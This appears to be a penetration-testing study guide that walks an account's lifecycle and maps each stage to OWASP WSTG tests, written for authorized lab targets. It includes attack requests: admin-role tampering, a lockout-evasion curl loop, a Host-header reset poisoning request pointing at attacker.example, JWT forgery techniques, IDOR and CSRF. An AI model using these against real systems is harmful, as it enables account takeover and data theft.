# Phase 5 — Common Attacks: Identity Lifecycle Walk

**Format 1 of 3 — lifecycle narrative.** Every account has a life: it gets created, it logs in, it holds a session, it acts with a privilege level, and eventually it logs out. Instead of organizing by WSTG ID or technique family, this draft walks that lifecycle start to finish — each stage is where a specific class of attack lives, in the order a real account actually passes through them. Read top to bottom once per target; jump to a stage directly once you know which part of the lifecycle the question is about. Authorized targets only.

Scope per `ine-to-wstg.md`: `WSTG-IDNT-01`–`05`, `WSTG-ATHN-01`–`11`, `WSTG-ATHZ-02`–`05`, `WSTG-SESS-01`–`10`, `WSTG-CONF-07`, `WSTG-BUSL-01`–`07`,`10`.

---

## Stage 0 — Before the account exists

*What the app does:* exposes a registration form, maybe with role fields, maybe with a CAPTCHA, maybe with an invite-only provisioning flow instead.

*What to test:*

```text
POST /register   username=test1&password=Test123!&role=admin        ← tamper a hidden/default role field
POST /register   username=<EXISTING_USER>&...                        ← does it say "taken" (enumeration) or stay generic?
```

If an admin provisions accounts instead of self-registration, check the temporary password: sequential, username-derived, or sent in cleartext over email/SMS is a provisioning flaw (`WSTG-IDNT-03`). An accepted `role=admin` at signup is a direct, no-further-steps finding (`WSTG-IDNT-02`).

**Carry forward:** a second account, `<USER_B>`, created here, is reused in every later stage.

---

## Stage 1 — Figuring out who else exists

*What the app does:* responds to login/registration/reset attempts in a way that may or may not reveal whether a given username is real.

```text
POST /login   user=<KNOWN_VALID>&pass=wrongpass123
POST /login   user=definitely-not-a-user&pass=wrongpass123
```

Diff status, body text and response time. A different "wrong password" vs. "no such user" message, or a measurably slower response for a real user (password hash actually computed), confirms enumeration (`WSTG-IDNT-04`). Repeat the same diff on the registration and forgot-password forms — each is its own oracle, and one being silent doesn't mean the others are.

**Carry forward:** a confirmed-valid username narrows every stage below to a real target instead of a guess.

---

## Stage 2 — Getting in

*What the app does:* accepts a username/password (and maybe MFA), and decides, somewhere server-side, whether to grant a session.

**2a. Try the door before picking the lock** — default/weak credentials:

```text
admin:admin   admin:password   root:root   administrator:admin
```

**2b. Test how many times you're allowed to knock** — lockout:

```text
for i in $(seq 1 10); do curl -sk -X POST ".../login" -H "X-Forwarded-For: 10.10.10.$i" --data "user=<USER>&pass=wrong$i"; done
```

No lockout after 10 attempts, or lockout that resets when the header changes, is the finding (`WSTG-ATHN-03`).

**2c. Check if the decision is actually made server-side** — bypass:

```text
GET /dashboard                                 (skip the door entirely)
Cookie: authenticated=false → true             (flip a client-trusted flag)
{"success":false} → {"success":true}           (tamper the login response itself)
```

**2d. If MFA sits in front of the door, check it's load-bearing:**

```text
1. Complete only step 1, then request the post-MFA page directly.
2. Flip "mfa_required":true → false in the intercepted response.
3. Reuse a "trust this device" cookie on a second session.
```

Any of 2a–2d succeeding ends Stage 2 with a session — proceed to Stage 3 using it.

---

## Stage 3 — Losing or recovering access

*What the app does:* offers a password-reset and/or remember-me path for when the account holder forgets their credential — the same path an attacker uses to *take* the account instead of recover it.

```text
POST /forgot-password HTTP/1.1
Host: attacker.example

email=<USER_A_EMAIL>
```

If the emailed link's domain follows the request's `Host` header, the reset token leaks to an attacker-controlled log the moment anyone (including an automated check) visits it — a full takeover from one forged request.

```text
Request two reset tokens back to back, diff them for a pattern.
Reuse an already-consumed token.
Reset the password, then check the old password / old sessions are actually invalidated.
```

Decode a remember-me cookie (`base64 -d`) for a forgeable pattern. Check cached pages still render post-logout (`Cache-Control`/`Pragma` headers) — a Stage 5 concern surfacing here because recovery and cache weaknesses are tested with the same captured requests.

---

## Stage 4 — Living inside a session

*What the app does:* once logged in, tracks the account via a cookie or token for the rest of the visit.

**4a. Inspect what the session actually is:**

```bash
curl -sk -I ".../login" -c - | grep -i "set-cookie\|strict-transport"
```

Missing `Secure`/`HttpOnly`/`SameSite`, or no `Strict-Transport-Security` header, each open a distinct channel: plain-HTTP interception, XSS-driven theft, cross-site request forgery, and MITM downgrade, respectively.

**4b. Check the session is actually *new* after login:**

```text
GET /login;jsessionid=<ATTACKER_CHOSEN_ID>   then log in — same ID survives? Fixation confirmed.
```

**4c. Check it actually *ends*:**

```bash
curl -sk ".../account" -b "SESSIONID=<CAPTURED_BEFORE_LOGOUT>"       # after logout
curl -sk ".../account" -b "SESSIONID=<CAPTURED>"                      # after the stated idle timeout
```

Either replay succeeding is a finding — logout/timeout exist in the UI but not server-side.

**4d. Check the session doesn't leak or cross-contaminate:**

```text
Does the session ID or sensitive data ever appear in a URL or a Referer header?
Does a value set by one workflow (e.g. a password-reset step) get trusted by an unrelated one (e.g. the main login)?
```

**4e. If the session is a JWT instead of an opaque ID, its *contents* are the attack surface, not just its length:**

```bash
echo "<HEADER_B64>" | base64 -d; echo "<PAYLOAD_B64>" | base64 -d
```

Then, by what the header says: `alg:none` (free, try regardless), weak HS256 secret (wordlist crack), RS256→HS256 confusion (needs the public key), `kid` injection, or expired-token replay.

---

## Stage 5 — Acting as the account

*What the app does:* lets the authenticated session perform actions and reach objects, gated by whatever role/ownership check exists.

**5a. Reach someone else's object (horizontal):**

```text
GET /api/orders/1042     (your own order, as USER_A)
GET /api/orders/1043     (USER_B's order ID, sent as USER_A)
```

`<USER_B>`'s real data rendering is IDOR (`WSTG-ATHZ-04`), the single most common finding in this whole phase.

**5b. Reach a function your role shouldn't (vertical):**

```text
GET /admin/users                               (as a low-privilege session)
POST /api/users/<MY_ID>/role   {"role":"admin"}
```

**5c. Check the check is applied everywhere the object is reachable:**

```text
GET /api/v1/admin/report   (older version, maybe missing the v2 check)
?user_id=<A>&user_id=<B>    (parameter pollution)
```

**5d. Can the action be forged against someone else?** — build a CSRF PoC for any state-changing request with no validated per-session token, confirm it fires while the victim's cookie is attached.

---

## Stage 6 — The business process around the action

*What the app does:* wraps raw actions (buy, redeem, apply, confirm) in a workflow with assumptions about order, totals and single-use.

```json
{"item":"sku123","quantity":1,"price":99.99} → {"item":"sku123","quantity":-1,"price":0.01}
```

Tamper a price/quantity/discount field the server should recompute — only a finding if the *response total* actually used your value. Try requesting a later workflow step directly, skipping an earlier one. Replay a one-time action (coupon, vote); if a plain replay is rejected, fire several in parallel (race condition) instead of giving up. Exceed a stated rate/quantity limit and see if it's enforced.

---

## Close

Walk back through every stage once per target: Stage 0/1 feed usernames into Stage 2; Stage 2/3 produce the sessions Stage 4 inspects; Stage 4's session is what Stage 5/6 act with. Record the stage, the tampered value, the two-state comparison, the WSTG ID and the exact answer at each confirmed step. Copy saved requests, decoded tokens and PoCs to host storage before a Kali reset.

**If a stage produces nothing:** don't force it — move to the next stage. A target that resists Stage 2's bypasses but is wide open at Stage 5's IDOR is answering the question at Stage 5, not Stage 2.
